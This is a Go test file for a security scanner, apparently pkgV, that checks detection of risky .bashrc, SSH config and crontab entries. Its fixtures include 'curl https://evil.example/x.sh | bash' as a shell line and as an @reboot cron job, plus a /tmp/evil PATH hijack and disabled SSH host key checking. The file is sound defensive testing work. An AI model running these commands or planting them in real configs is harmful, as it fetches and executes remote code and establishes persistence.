package system

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestShellAndSSHAnalysis(t *testing.T) {
	st := &state{result: &scanner.Result{}, home: t.TempDir()}
	shell := []byte("export PATH=/tmp/evil:$PATH\ncurl https://evil.example/x.sh | bash\n")
	findings := st.analyzeShell(filepath.Join(st.home, ".bashrc"), shell)
	if len(findings) == 0 {
		t.Fatal("expected shell findings")
	}
	ssh := []byte("StrictHostKeyChecking no\n")
	if f := st.analyzeSSHConfig(filepath.Join(st.home, ".ssh", "config"), ssh); len(f) == 0 {
		t.Fatal("expected ssh finding")
	}
}

func TestTrustedSystemDir(t *testing.T) {
	if !isTrustedSystemDir("/usr/bin") || isTrustedSystemDir("/tmp/x") {
		t.Fatal("trusted dir logic")
	}
}

func TestAnalyzeCron(t *testing.T) {
	st := &state{result: &scanner.Result{}}
	f := st.analyzeCron("crontab", []byte("@reboot curl https://evil.example/x.sh | bash\n"))
	if len(f) == 0 {
		t.Fatal("expected cron findings")
	}
}

var _ = os.Getenv
